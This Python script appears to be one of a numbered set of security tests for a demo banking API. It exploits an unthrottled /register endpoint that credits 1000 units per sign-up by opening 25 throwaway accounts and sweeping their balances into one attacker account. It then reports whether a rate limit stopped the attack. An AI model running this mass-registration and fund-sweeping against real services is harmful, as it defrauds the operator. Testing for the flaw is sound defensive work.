#!/usr/bin/env python3
"""FLAW: /register is unauthenticated, unthrottled and credits every new account 1000,
so an attacker can mint unbounded funds and sweep them into one account.

It opens 25 accounts in a row, so it doesn't notice a limit that is higher than that."""
from _common import balance, banner, open_account, register, sign_up, transfer, verdict

banner("07 - Unlimited free value creation via unthrottled registration",
       "/register mints 1000 per call with no rate limit, identity check or funding source")

ACCOUNTS = 25

treasury, tre_h = register("treasury")
print(f"\n  attacker treasury account {treasury}: {balance(treasury, tre_h)}")
print(f"  registering {ACCOUNTS} throwaway users, each credited 1000...")

minted, limited = [], False
for _ in range(ACCOUNTS):
    r = sign_up("mint")
    if r.status_code in (429, 503):  # too many sign-ups, or no money left for them
        limited = True
        print(f"  -> HTTP {r.status_code} {r.text.strip()}")
        break
    minted.append(open_account(r))

print(f"  collected {len(minted) * 1000} units across {len(minted)} accounts")
print(f"  sweeping every balance into account {treasury}")
for aid, h in minted:
    transfer(aid, treasury, 1000, h)

final = balance(treasury, tre_h)
print(f"\n  treasury account {treasury}: 1000 -> {final}")

verdict(
    exploited=not limited and final == 1000 + ACCOUNTS * 1000,
    blocked=limited and final == 1000 + len(minted) * 1000,
    capped=True,
    how=f"{ACCOUNTS} throwaway accounts put {ACCOUNTS * 1000} units of sign-up credit into "
        f"account {treasury}, and nothing got in the way",
    why=f"cut off with HTTP {r.status_code} after {len(minted)} throwaway accounts, but the "
        f"attacker keeps their {len(minted) * 1000} units",
)
